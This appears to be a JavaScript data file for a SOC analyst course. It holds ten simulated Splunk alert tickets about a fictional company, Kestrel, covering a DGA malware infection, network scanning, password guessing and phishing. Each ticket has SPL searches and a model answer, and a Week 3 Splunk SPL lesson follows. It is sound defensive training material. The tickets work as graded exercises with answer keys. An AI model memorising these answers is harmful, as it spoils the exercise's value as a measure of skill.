window.SOC_addTechniques([
  { id: 'T1046', name: 'T1046 Network Service Discovery' },
  { id: 'T1110.001', name: 'T1110.001 Brute Force: Password Guessing' },
  { id: 'T1568.002', name: 'T1568.002 Dynamic Resolution: Domain Generation Algorithms' },
  { id: 'T1071.001', name: 'T1071.001 Application Layer Protocol: Web Protocols' },
  { id: 'T1110', name: 'T1110 Brute Force' },
  { id: 'T1078.002', name: 'T1078.002 Valid Accounts: Domain Accounts' },
  { id: 'T1566', name: 'T1566 Phishing' },
  { id: 'T1021', name: 'T1021 Remote Services' },
  { id: 'T1021.001', name: 'T1021.001 Remote Services: Remote Desktop Protocol' },
  { id: 'T1071', name: 'T1071 Application Layer Protocol' },
  { id: 'T1071.004', name: 'T1071.004 Application Layer Protocol: DNS' },
  { id: 'T1568', name: 'T1568 Dynamic Resolution' }
]);

window.SOC_addAlerts([
  { id: 'w3-queue', week: 3, title: 'SIEM alert queue (Wednesday)', note: 'Wednesday 2027-01-27, queue as of 12:00 CST. Ten Splunk alerts from six detection rules. Each ticket opens its alert search in Kestrel Search: refine it until the logs decide the ticket. Model answers are shown after each submission.' }
], [
{
  id: 'KST-3101', set: 'w3-queue', time: '2027-01-26 20:11 CST', source: 'Splunk alert: KST - Auth - Privileged logon to domain controller outside business hours', toolSeverity: 'High',
  title: 'adm_jsmith RDP logon to KST-DC-01 at night',
  context: [['Account', 'KESTREL\\adm_jsmith (IT operations admin, Jordan Smith)'], ['Host', 'KST-DC-01 (domain controller, 10.20.1.10)'], ['Rule', 'Every 15 minutes: EventCode=4624 LogonType=10 by an adm_ account on a KST-DC host between 23:00 and 13:00 UTC. Throttled 4 hours per account.'], ['Asset criticality', 'Critical (domain controller)']],
  evidence: `Alert result (UTC)
_time                 ComputerName  TargetUserName  IpAddress     LogonType  WorkstationName
2027-01-27 02:10:14   KST-DC-01     adm_jsmith      10.10.40.12   10         KST-IT-WS-002`,
  pivots: [['Change calendar', 'CHG-2252: "Emergency renewal of the LDAPS certificates on KST-DC-01 and KST-DC-02", approved by Tom Brennan, 2027-01-26 20:00 to 21:30 CST, owner jsmith, work done by RDP from KST-IT-WS-002.'], ['PAM', 'adm_jsmith credential checked out by jsmith at 20:06 CST for CHG-2252, MFA satisfied.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:winauth earliest="01/27/2027:00:00:00" latest="01/27/2027:06:00:00" EventCode=4624 LogonType=10 ComputerName=KST-DC-01 | table _time, ComputerName, TargetUserName, IpAddress, WorkstationName', datasets: ['w03-kestrel-winauth-2027-01-27'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1021.001', 'T1021', 'T1078.002', 'T1078'], escalate: false },
  explain: 'The alert search only looks at KST-DC-01 logons. Drop the host filter and add the logoffs (TargetUserName=adm_jsmith EventCode IN (4624, 4634), whole night): two RDP sessions, KST-DC-01 02:10 to 02:38 UTC and KST-DC-02 02:41 to 03:04 UTC (20:10 to 21:04 CST), both from 10.10.40.12, KST-IT-WS-002, Jordan Smith\'s workstation, inside the CHG-2252 window, and no other adm_jsmith logons until his normal daytime work. Benign true positive, P4, cite CHG-2252 and the PAM checkout. A session from another host, or one running past 21:30 CST, would be an escalation.'
},
{
  id: 'KST-3102', set: 'w3-queue', time: '2027-01-26 23:10 CST', source: 'Splunk alert: KST - Network - Internal host connecting to many server ports', toolSeverity: 'High',
  title: 'Internal source touched 120 server ports in 10 minutes',
  context: [['Source', '10.20.5.40'], ['Targets', 'Server zone (10.20.0.0/16)'], ['Rule', 'Every 10 minutes: kestrel:fw dest_zone=servers, 50 or more distinct dest_ip:dest_port pairs from one src_ip. Throttled 2 hours per src_ip.'], ['Asset criticality', 'High (server subnet)']],
  evidence: `Alert result (UTC, 10-minute bin)
_time                 src_ip       pairs  hosts  ports  action
2027-01-27 05:00:00   10.20.5.40   120    3      45     allowed`,
  pivots: [['Scan schedule', 'SCAN-SRV-WEEKLY: credentialed vulnerability scan of the server VLANs every Wednesday 05:00 to 07:00 UTC from KST-VSCAN-01 using svc_scan. Owner: SOC (Dana Whitfield).'], ['Tuning backlog', 'TUNE-044 (exclude KST-VSCAN-01 during the approved scan window) is open.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:fw earliest="01/27/2027:05:00:00" latest="01/27/2027:05:10:00" dest_zone=servers | eval pair=dest_ip.":".dest_port | stats dc(pair) AS pairs, dc(dest_ip) AS hosts, dc(dest_port) AS ports, values(action) AS action BY src_ip | where pairs>=50', datasets: ['w03-kestrel-fw-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1046'], escalate: false },
  explain: 'Widen the window to the night and look the source up: lookup kestrel_assets ip AS src_ip OUTPUT host gives KST-VSCAN-01. src_ip=10.20.5.40 shows 540 connections to 12 servers on the same 45 ports from 05:00:12 to 05:44:42 UTC, all allowed by rule seg-vscan-to-servers, and kestrel:winauth shows svc_scan logons (4624 with 4672) from 10.20.5.40 on all ten Windows servers it scanned, minutes apart in scan order: a credentialed scan. Source, account and time all match SCAN-SRV-WEEKLY. Benign true positive, P4, add the case to TUNE-044. Compare KST-3105, where the same rule fires on a source that is not in the inventory.'
},
{
  id: 'KST-3103', set: 'w3-queue', time: '2027-01-27 03:00 CST', source: 'Splunk alert: KST - DNS - Query volume above 400 per hour from one host', toolSeverity: 'Medium',
  title: 'DNS query volume: 618 queries in one hour from 10.20.3.20',
  context: [['Source', '10.20.3.20'], ['Rule', 'Hourly over the previous hour: kestrel:dns count per src_ip > 400. The busiest normal host sends about 15 queries an hour.'], ['Asset', 'Not enriched: this rule has no asset lookup yet']],
  evidence: `Alert result (UTC)
_time                 src_ip       count
2027-01-27 08:00:00   10.20.3.20   618`,
  pivots: [['Change calendar', 'CHG-2247: "Enable reverse DNS (PTR) enrichment of external IPs in the Zeek logs on KST-NSM-01, with a one-time backfill of the last 7 days of addresses", approved, Wednesday 02:00 to 03:00 CST, owner ysato.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:dns earliest="01/27/2027:00:00:00" latest="01/27/2027:12:00:00" | bin _time span=1h | stats count BY _time, src_ip | where count>400', datasets: ['w03-kestrel-dns-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1071.004', 'T1071', 'T1568.002', 'T1568'], escalate: false },
  explain: 'kestrel_assets maps 10.20.3.20 to KST-NSM-01, the Zeek and Suricata sensor. src_ip=10.20.3.20 | stats count BY record_type, reply_code shows only PTR lookups (419 NXDOMAIN, 199 NOERROR) from 08:00:05 to 08:45:43 UTC (02:00 to 02:45 CST), every one a reverse lookup of an outside address under in-addr.arpa. That is exactly the backfill in CHG-2247. Benign true positive, P4, cite the change. Tuning: count PTR lookups from the sensor separately rather than excluding the host, so a real tunnel from it would still alert. KST-3104 is the same rule on a host where the volume is not explained.'
},
{
  id: 'KST-3104', set: 'w3-queue', time: '2027-01-27 08:00 CST', source: 'Splunk alert: KST - DNS - Query volume above 400 per hour from one host', toolSeverity: 'Medium',
  title: 'DNS query volume: 459 queries in one hour from 10.10.20.25',
  context: [['Source', '10.10.20.25'], ['Rule', 'Hourly over the previous hour: kestrel:dns count per src_ip > 400. The busiest normal host sends about 15 queries an hour.'], ['Asset', 'Not enriched: this rule has no asset lookup yet']],
  evidence: `Alert result (UTC)
_time                 src_ip        count
2027-01-27 13:00:00   10.10.20.25   459`,
  pivots: [['EDR', 'Agent on the host reports healthy. No detections today.'], ['Threat intel', 'kestrel_ioc has no indicator for this host\'s DNS names.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:dns earliest="01/27/2027:12:00:00" latest="01/27/2027:15:00:00" | bin _time span=1h | stats count BY _time, src_ip | where count>400', datasets: ['w03-kestrel-dns-2027-01-27', 'w03-kestrel-proxy-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1568.002', 'T1568', 'T1071.001', 'T1071'], escalate: true },
  explain: '10.10.20.25 is KST-FIN-WS-025 (cfoster, Finance). Group its DNS by reply_code: from 13:12:03 UTC it asked for more than 450 random 10- to 16-letter names under .test, each once, all NXDOMAIN, until krvdqzmwtplhx.test resolved to 198.51.100.61 at 13:57:44, and then the random names stopped. That is a domain generation algorithm finding its server (T1568.002). Pivot the host into kestrel:proxy: 94 POSTs to https://krvdqzmwtplhx.test/gate.php from 13:57:50 to 17:57 UTC as user cfoster, with an outdated MSIE 7.0 user agent (T1071.001). Confirmed malware on one host: true positive, P2, escalate, ask Tier 2 to isolate the host in EDR and block the domain and IP. Note that the callbacks are 1 to 4 minutes apart at random, so the beaconing rule (stdev under 30 seconds) never saw them.'
},
{
  id: 'KST-3105', set: 'w3-queue', time: '2027-01-27 08:40 CST', source: 'Splunk alert: KST - Network - Internal host connecting to many server ports', toolSeverity: 'High',
  title: 'Internal source touched 144 server ports in 10 minutes',
  context: [['Source', '10.10.30.71 (Engineering user subnet)'], ['Targets', 'Server zone (10.20.0.0/16)'], ['Rule', 'Every 10 minutes: kestrel:fw dest_zone=servers, 50 or more distinct dest_ip:dest_port pairs from one src_ip. Throttled 2 hours per src_ip.'], ['Asset criticality', 'High (server subnet)']],
  evidence: `Alert result (UTC, 10-minute bin)
_time                 src_ip        pairs  hosts  ports  action
2027-01-27 14:30:00   10.10.30.71   144    12     12     allowed blocked`,
  pivots: [['DHCP', '10.10.30.71 leased at 14:22 UTC to MAC 00:1c:42:9e:51:07, client name DESKTOP-7Q2M4KD.'], ['Change calendar', 'No change today involves scanning from the user subnets.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:fw earliest="01/27/2027:14:30:00" latest="01/27/2027:14:40:00" dest_zone=servers | eval pair=dest_ip.":".dest_port | stats dc(pair) AS pairs, dc(dest_ip) AS hosts, dc(dest_port) AS ports, values(action) AS action BY src_ip | where pairs>=50', datasets: ['w03-kestrel-fw-2027-01-27', 'w03-kestrel-winauth-2027-01-27', 'w03-kestrel-dns-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1046'], escalate: true },
  explain: '10.10.30.71 is not in kestrel_assets and the DHCP name DESKTOP-7Q2M4KD is not a Kestrel naming pattern: an unmanaged device on the Engineering subnet. Search the IP everywhere (index=kestrel src_ip=10.10.30.71 OR IpAddress=10.10.30.71, whole day): DNS lookups for _ldap._tcp.dc._msdcs and _kerberos at 14:24 UTC (finding the domain controllers), the scan itself from 14:31:02 to 14:35:34 (12 servers x 12 ports: 22, 53, 80, 88, 135, 139, 389, 443, 445, 1433, 3389, 5985), then 28 failed logons for jprice and successful logons as jprice to KST-DC-01, KST-FS-01 and KST-SQL-01 (KST-3106). Network service discovery (T1046) by an unknown device that went on to compromise an account: true positive, P2, escalate, and work it together with KST-3106. Contrast KST-3102, the same rule on the approved scanner.'
},
{
  id: 'KST-3106', set: 'w3-queue', time: '2027-01-27 09:00 CST', source: 'Splunk alert: KST - Auth - Brute force against single account', toolSeverity: 'Medium',
  title: 'Brute force: 27 failed logons for jprice in 10 minutes',
  context: [['Account', 'jprice (Engineering)'], ['Source', '10.10.30.71'], ['Rule', 'Every 10 minutes: EventCode=4625, 20 or more per TargetUserName and IpAddress in a 10-minute bin. Throttled 60 minutes per TargetUserName.'], ['Asset criticality', 'Standard']],
  evidence: `Alert result (UTC, 10-minute bin)
_time                 TargetUserName  IpAddress     count  substatus
2027-01-27 14:50:00   jprice          10.10.30.71   27     0xC000006A`,
  pivots: [['Account baseline', 'jprice normally logs on from KST-ENG-WS-063 (10.10.30.63). Password last changed 2026-04-02.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:winauth EventCode=4625 earliest="01/27/2027:14:50:00" latest="01/27/2027:15:00:00" | stats count, values(SubStatus) AS substatus BY TargetUserName, IpAddress | where count>=20', datasets: ['w03-kestrel-winauth-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1110.001', 'T1110', 'T1078', 'T1078.002'], escalate: true },
  explain: 'Remove the EventCode filter and widen the window: IpAddress=10.10.30.71 EventCode IN (4624, 4625). 28 failures for jprice, all 0xC000006A (wrong password for a real account), one every 20 seconds from 14:51:10 UTC, from WorkstationName DESKTOP-7Q2M4KD, then a 4624 for jprice from the same IP at 15:00:31 on KST-DC-01, 15:03:10 on KST-FS-01 and 15:09:44 on KST-SQL-01. jprice\'s own logons come from KST-ENG-WS-063. Password guessing that worked (T1110.001, then T1078 Valid Accounts) from an unmanaged device: compromise of a standard account, true positive, P2, escalate. Recommend disabling jprice and resetting the password, finding the device by its switch port, and reviewing what it read on KST-FS-01.'
},
{
  id: 'KST-3107', set: 'w3-queue', time: '2027-01-27 09:20 CST', source: 'Splunk alert: KST - Auth - Brute force against single account', toolSeverity: 'Medium',
  title: 'Brute force: 22 failed logons for hkim in 10 minutes',
  context: [['Account', 'hkim (Engineering)'], ['Source', '10.10.30.60'], ['Rule', 'Every 10 minutes: EventCode=4625, 20 or more per TargetUserName and IpAddress in a 10-minute bin. Throttled 60 minutes per TargetUserName.'], ['Asset criticality', 'Standard']],
  evidence: `Alert result (UTC, 10-minute bin)
_time                 TargetUserName  IpAddress     count  substatus
2027-01-27 15:10:00   hkim            10.10.30.60   22     0x0`,
  pivots: [['Help desk', 'INC-4502 opened 09:31 CST by hkim: "locked out again, cannot open the S: drive".']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:winauth EventCode=4625 earliest="01/27/2027:15:10:00" latest="01/27/2027:15:20:00" | stats count, values(SubStatus) AS substatus BY TargetUserName, IpAddress | where count>=20', datasets: ['w03-kestrel-winauth-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1110.001', 'T1110'], escalate: false },
  explain: 'Search every hkim event for the day, oldest first (TargetUserName=hkim | sort 0 _time | table _time, EventCode, ComputerName, IpAddress, Status, SubStatus, TargetDomainName). At 14:58:12 UTC hkim changed his own password (4723). From 15:04:30 his own workstation, KST-ENG-WS-060 (10.10.30.60), failed against KST-FS-01 about every 27 seconds: the first five with Status 0xC000006D and SubStatus 0xC000006A (wrong password), then the 4740 lockout at 15:06:19 with caller computer KST-ENG-WS-060, then Status 0xC0000234 (account locked out) with SubStatus 0x0 for the rest. adm_wcole unlocked the account (4767) at 15:39:30, hkim logged on at 15:41:02 and the failures stopped. The repeated failures really happened, so the rule fired correctly; the cause is hkim\'s own mapped drive retrying the old password, not anyone guessing it. Benign true positive, P4, no escalation, the same call as a saved stale password anywhere else. Ask the help desk to clear the saved credential on KST-ENG-WS-060. The SubStatus 0x0 in the alert row only means the account was already locked: the lockout code is in Status, not SubStatus.'
},
{
  id: 'KST-3108', set: 'w3-queue', time: '2027-01-27 09:34 CST', source: 'Splunk alert: KST - Proxy - First request to a newly registered domain', toolSeverity: 'Low',
  title: 'First request to newly registered domain www.fluidtech-expo.example',
  context: [['User', 'gward (Engineering)'], ['Domain', 'www.fluidtech-expo.example, registered 2027-01-12'], ['Rule', 'Every 5 minutes: first proxy request in 30 days to a dest_host in category newly-registered-domain'], ['Asset criticality', 'Standard']],
  evidence: `Alert result (UTC)
_time                 user   src_ip        http_method  url                                  status  action
2027-01-27 15:31:22   gward  10.10.30.62   GET          https://www.fluidtech-expo.example/  200     allowed`,
  pivots: [['Email gateway', 'At 15:20 UTC marketing@kestrelmfg.example (internal sender) emailed Engineering and Plant 1 staff "FluidTech Expo 2027: our booth and the exhibitor floor plan", linking to www.fluidtech-expo.example.'], ['WHOIS', 'Registered 2027-01-12 by the expo organizer, the same organization that ran the 2026 expo on an older domain.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:proxy earliest="01/27/2027:15:30:00" latest="01/27/2027:15:32:00" category=newly-registered-domain | table _time, user, src_ip, http_method, url, status, action', datasets: ['w03-kestrel-proxy-2027-01-27'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1566.002', 'T1566'], escalate: false },
  explain: 'Widen to the rest of the day and group: dest_host=www.fluidtech-expo.example | stats count, values(http_method), values(status) BY user. Seven users from Engineering and Plant 1, 28 requests, GET only, all 200, normal browser user agents, pages such as /exhibitors, /floorplan and /hotels, starting ten minutes after an internal marketing email. Nobody posted a form or downloaded a file. The domain really is new, so the rule was right, and the visits are business browsing: benign true positive, P4. Compare KST-3110, where the same rule caught a credential-harvesting page.'
},
{
  id: 'KST-3109', set: 'w3-queue', time: '2027-01-27 10:00 CST', source: 'Splunk alert: KST - Proxy - Possible C2 beaconing (regular interval)', toolSeverity: 'High',
  title: 'Possible beaconing: 8 hosts to lic.cadworks-vendor.example',
  context: [['Rule', 'Hourly over the last 4 hours: streamstats gap per src_ip and dest_host, count >= 20 AND stdev(gap) < 30 seconds. Trigger once, throttled 24 hours.'], ['Results', '8 rows'], ['Asset criticality', 'Standard (workstations)']],
  evidence: `Alert result (UTC, window 12:00 to 16:00)
src_ip        dest_host                     count  avg_gap  sd_gap
10.10.30.60   lic.cadworks-vendor.example   30     300      1.7
10.10.30.74   lic.cadworks-vendor.example   29     300      2.1
10.10.30.62   lic.cadworks-vendor.example   29     300      2.0
10.10.30.63   lic.cadworks-vendor.example   28     299.9    2.3
10.10.30.64   lic.cadworks-vendor.example   27     299.8    2.1
10.10.30.75   lic.cadworks-vendor.example   26     300.1    2.2
10.10.30.66   lic.cadworks-vendor.example   25     299.3    1.7
10.10.30.67   lic.cadworks-vendor.example   25     300      2.1`,
  pivots: [['Change calendar', 'CHG-2249: "Upgrade CadWorks to 2027.1 on all Engineering workstations; licences now renewed over HTTPS from lic.cadworks-vendor.example", completed 2027-01-26.'], ['Threat intel', 'No kestrel_ioc entry for lic.cadworks-vendor.example.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:proxy earliest="01/27/2027:12:00:00" latest="01/27/2027:16:00:00" | sort 0 _time | streamstats current=f last(_time) AS prev BY src_ip, dest_host | eval gap=_time-prev | stats count, avg(gap) AS avg_gap, stdev(gap) AS sd_gap BY src_ip, dest_host | where count>=20 AND sd_gap<30', datasets: ['w03-kestrel-proxy-2027-01-27', 'w03-kestrel-assets'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1071.001', 'T1071'], escalate: false },
  explain: 'Compare the rows with each other: dest_host=lic.cadworks-vendor.example | stats count, dc(src_ip), values(src_ip), values(user), values(url), values(http_user_agent) BY dest_host. Eight Engineering workstations (10.10.30.60, .62, .63, .64, .66, .67, .74 and .75, one per engineer), the same POST to /api/v3/lease/renew every 300 seconds, about 420 bytes out and 620 back, user agent CadWorksLicenseClient/2027.1, starting when each engineer opened CAD. The traffic really is regular, so the rule fired correctly; it is the licence client that CHG-2249 approved, not command and control. Benign true positive, P4. Tune with a narrow, documented exclusion (this dest_host with this user agent), not a lower threshold. And remember KST-3104: real malware with random gaps of 1 to 4 minutes sailed under this rule.'
},
{
  id: 'KST-3110', set: 'w3-queue', time: '2027-01-27 10:07 CST', source: 'Splunk alert: KST - Proxy - First request to a newly registered domain', toolSeverity: 'Low',
  title: 'First request to newly registered domain kestrelmfg-benefits.example',
  context: [['User', 'abrown (HR)'], ['Domain', 'kestrelmfg-benefits.example, registered 2027-01-24'], ['Rule', 'Every 5 minutes: first proxy request in 30 days to a dest_host in category newly-registered-domain'], ['Asset criticality', 'Standard']],
  evidence: `Alert result (UTC)
_time                 user    src_ip        http_method  url                                                status  action
2027-01-27 16:06:40   abrown  10.10.50.21   GET          https://kestrelmfg-benefits.example/enroll?u=abrown  200     allowed`,
  pivots: [['WHOIS', 'Registered 2027-01-24 through a privacy service. Not in the Kestrel partner register.'], ['HR', 'Benefits enrollment runs only through benefits-broker.example under DSA-019. HR sent no enrollment email this week.']],
  links: [{ label: 'Run the alert search in Kestrel Search', tool: 'search', q: 'index=kestrel sourcetype=kestrel:proxy earliest="01/27/2027:16:05:00" latest="01/27/2027:16:08:00" category=newly-registered-domain | table _time, user, src_ip, http_method, url, status, action', datasets: ['w03-kestrel-proxy-2027-01-27'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1566.002', 'T1566'], escalate: true },
  explain: 'A lookalike of Kestrel\'s own name, registered three days ago, offering benefits enrollment that HR did not send. Widen to the rest of the day and group: dest_host=kestrelmfg-benefits.example | stats count BY user, http_method, status, action. Eight users requested the page, each with their own ?u= value (a targeted phishing link, T1566.002). Six reached it; rwalsh and sowens were blocked after the proxy reclassified the domain as phishing. One user, zhayes (HR), sent a POST to /enroll/login at 16:11:52 UTC and got a 302 to /enroll/complete: she submitted her credentials. Treat zhayes as a compromised standard account: true positive, P2, escalate. Recommend resetting her password, revoking her sessions, reviewing her sign-ins, purging the email from all mailboxes and blocking the domain.'
}
]);

window.SOC_WEEKS.push({
  n: 3,
  status: 'ready',
  title: 'SIEM I: Splunk SPL',
  goal: 'Answer investigation questions in Splunk and save the searches for the next analyst.',
  objectives: ['1.3'],
  tools: ['Kestrel Search (SPL, with Save As > Report)', 'SOC Console (Week 3 SIEM alert queue)', 'Kestrel week 3 datasets'],
  deliverable: '15 saved SPL searches with write-ups',
  days: [
    {
      n: 1,
      title: 'How Splunk works and basic search',
      summary: 'Indexes, sourcetypes, fields and the time picker; answer questions about a day of Kestrel logs.',
      learn: { html: `
<p>A SIEM (security information and event management) system collects logs from across the company, stores them in one place, and lets an analyst search them fast. At Kestrel the SIEM is <strong>Splunk Enterprise</strong> on KST-SPLUNK-01 (10.20.3.15). This week you learn to ask Splunk questions in its query language, SPL (Search Processing Language), and to save the answers so the next analyst does not start from zero.</p>
<p>In this course you write SPL in <strong>Kestrel Search</strong>, the SIEM search page built into this site (Search in the top menu). It runs the same Search Processing Language as Splunk's Search &amp; Reporting app, with the same search bar, time picker, timeline, fields sidebar and Events, Statistics and Visualization tabs, so every search you write here works in Splunk at your first SOC job. Splunk's own name and screens appear in this lesson because that is what you will meet at work and on the exam.</p>
<p>Why this matters: almost every alert you triage ends with "go look in the SIEM." The alert tells you something happened. The SIEM tells you what happened before it, after it, and everywhere else. An analyst who can write a clean search in two minutes closes tickets that another analyst escalates out of uncertainty.</p>

<h4>How data gets into Splunk</h4>
<p>Splunk has three main roles. In a small lab they can all run on one machine; at Kestrel they are separate.</p>
<table>
<tr><th>Component</th><th>What it does</th><th>Kestrel example</th></tr>
<tr><td>Forwarder</td><td>A small agent on a log source that reads files or event logs and sends them on. The <strong>Universal Forwarder</strong> (UF) only ships data. A <strong>Heavy Forwarder</strong> (HF) is a full Splunk install that can parse, filter and route data before sending it.</td><td>A UF on each domain controller reads the Windows Security log. A heavy forwarder in the DMZ collects the firewall syslog.</td></tr>
<tr><td>Indexer</td><td>Receives data, breaks it into events, finds each event's timestamp, and writes it to disk in an <strong>index</strong>. Indexers also do most of the work when you search.</td><td>KST-SPLUNK-01 indexes about 60 GB a day.</td></tr>
<tr><td>Search head</td><td>The web interface. It sends your search to the indexers and merges the results.</td><td>The Splunk web page you log in to.</td></tr>
</table>
<p>Two more pieces you will hear about: the <strong>deployment server</strong> pushes configuration to thousands of forwarders, and the <strong>HTTP Event Collector</strong> (HEC) accepts events sent over HTTPS with a token, which is how many cloud services and scripts send data. Splunk is usually licensed by how many gigabytes it ingests per day, which is why SOC managers argue about which logs are worth collecting.</p>

<h4>Indexes and retention</h4>
<p>An <strong>index</strong> is a named store of events, such as <code>wineventlog</code>, <code>firewall</code> or <code>web</code>. Indexes matter for three reasons: they control <strong>who can see what</strong> (roles are granted access per index), they control <strong>how long data is kept</strong> (retention is set per index), and they make searches <strong>faster</strong> (searching one index skips the others). Inside an index, data is stored in time-ordered <strong>buckets</strong> that age from hot (being written) to warm, cold, and finally frozen (deleted or archived). When an investigator asks "do we still have logs from October?" the answer depends on the retention of that index.</p>
<p>In this week's labs everything is already loaded into one index, <code>kestrel</code>, with a different sourcetype for each kind of log. Several days of data share that index, so the time range is what separates Monday from Wednesday.</p>

<h4>Events and the default fields</h4>
<p>An <strong>event</strong> is one record: one log line, one Windows event, one CSV row. Every event in Splunk carries a set of default fields, whether or not the original log had them.</p>
<table>
<tr><th>Field</th><th>Meaning</th><th>Example</th></tr>
<tr><td><code>_time</code></td><td>The event's timestamp, parsed when the data was indexed. Everything in Splunk is ordered by it.</td><td>2027-01-25 15:34:14</td></tr>
<tr><td><code>_raw</code></td><td>The original text of the event, exactly as received.</td><td>The full log line</td></tr>
<tr><td><code>host</code></td><td>The device the event came from (or the one the forwarder reports).</td><td>KST-WEB-01</td></tr>
<tr><td><code>source</code></td><td>Where the data was read from: a file path, an event log channel, a network port.</td><td>/var/log/nginx/access.log</td></tr>
<tr><td><code>sourcetype</code></td><td>The format of the data. It tells Splunk how to break lines, find the timestamp, and extract fields.</td><td>access_combined</td></tr>
<tr><td><code>index</code></td><td>Which index the event is stored in.</td><td>kestrel</td></tr>
</table>
<p>The <strong>sourcetype</strong> is the one beginners underrate. Two events from the same host can have different sourcetypes (a web server sends both access logs and error logs), and two hosts can share one sourcetype (every nginx server sends <code>access_combined</code>). When you search, <code>sourcetype</code> is how you say "I want firewall logs, not DNS logs."</p>

<h4>Fields: index time and search time</h4>
<p>A <strong>field</strong> is a name/value pair such as <code>status=404</code> or <code>TargetUserName=dlang</code>. Splunk creates most fields at <strong>search time</strong>: it applies extraction rules for the sourcetype when you run the search, which is why you can add a new extraction today and use it on last year's data. A few fields are created at <strong>index time</strong> and stored on disk: the default fields above, plus all columns of structured data such as CSV and JSON when the sourcetype uses indexed extractions. This difference comes back on Wednesday when you meet <code>tstats</code>, which can only see indexed fields.</p>
<p>For the built-in <code>access_combined</code> sourcetype (Apache and nginx combined log format) Splunk extracts <code>clientip</code>, <code>method</code>, <code>uri</code>, <code>uri_path</code>, <code>status</code>, <code>bytes</code>, <code>referer</code> and <code>useragent</code> for you. For this week's CSV files, every column header becomes a field name.</p>

<h4>The time picker</h4>
<p>Every search runs over a time range. The time picker next to the search bar offers presets (Last 15 minutes, Last 24 hours, All time), relative ranges, and exact date and time ranges. Two rules save hours:</p>
<ol>
<li><strong>Always narrow the time first.</strong> A search over "All time" on a real SIEM reads every bucket in every index you can see. It is slow and it annoys the people who share the search head. Start with the window around the alert, then widen.</li>
<li><strong>Know which time zone you are looking at.</strong> Splunk stores <code>_time</code> as an absolute moment and displays it in the time zone set in your user preferences. Kestrel's logs are in UTC, while the business runs on Central time (UTC-6 in winter). 08:00 in Kansas City is 14:00 UTC. Kestrel Search's time zone preference is set to UTC, so the times you see match the logs; at work, set your Splunk time zone preference to UTC for the same reason. The Events list shows each event's time the way Splunk does, as date and 12-hour time on two lines (<code>1/25/27</code> over <code>10:56:36.000 PM</code>), while tables show <code>_time</code> as <code>2027-01-25 22:56:36</code>. Both are the same moment; lab answers accept either form.</li>
</ol>
<p>You can also put the time range in the search itself, which overrides the picker and makes a saved search repeatable:</p>
<pre>index=kestrel sourcetype=kestrel:winauth earliest=-24h latest=now
index=kestrel sourcetype=kestrel:winauth earliest=-1d@d latest=@d
index=kestrel sourcetype=kestrel:winauth earliest="01/25/2027:08:00:00" latest="01/25/2027:10:00:00"</pre>
<p>The <code>@</code> means "snap to": <code>-1d@d</code> is midnight at the start of yesterday, and <code>@d</code> is midnight today, so the second line is exactly yesterday. Absolute times use the format month/day/year:hour:minute:second. <code>earliest</code> is inclusive and <code>latest</code> is exclusive, so the third line covers 08:00:00 up to 09:59:59.</p>

<h4>Search language basics</h4>
<p>The first part of every search, before any pipe, is the base search: it picks which events come back. The rules:</p>
<table>
<tr><th>You write</th><th>Splunk reads</th></tr>
<tr><td><code>index=kestrel sourcetype=kestrel:winauth 4625</code></td><td>All three conditions must match. Spaces mean AND.</td></tr>
<tr><td><code>EventCode=4624 OR EventCode=4625</code></td><td>Either. Boolean operators must be UPPERCASE.</td></tr>
<tr><td><code>EventCode IN (4624, 4625, 4740)</code></td><td>Shorthand for a list of ORs.</td></tr>
<tr><td><code>NOT action=allowed</code></td><td>Events where action is not "allowed", <strong>including</strong> events with no action field at all.</td></tr>
<tr><td><code>action!=allowed</code></td><td>Events that have an action field whose value is not "allowed". Events without the field are excluded.</td></tr>
<tr><td><code>TargetUserName=adm_*</code></td><td>Wildcard. Trailing wildcards are cheap; leading wildcards (<code>*admin</code>) are slow because Splunk cannot use its index of terms.</td></tr>
<tr><td><code>"WPScan v3.8.25"</code></td><td>Quotes keep a phrase together and protect characters such as spaces and slashes.</td></tr>
<tr><td><code>bytes&gt;100000</code></td><td>Numeric comparison on a field.</td></tr>
</table>
<p>Field <strong>names</strong> are case sensitive (<code>EventCode</code> is not <code>eventcode</code>). Field <strong>values</strong> in the base search are not (<code>action=BLOCKED</code> matches "blocked"). Free-text terms such as <code>4625</code> match that whole term anywhere in <code>_raw</code> (whole terms only: <code>admin</code> does not match <code>webadmin</code>; write <code>*admin</code> for that), which is quick to type but can match the wrong thing, such as a port number or a byte count. Prefer <code>field=value</code> when you know the field.</p>

<h4>Search modes and the field sidebar</h4>
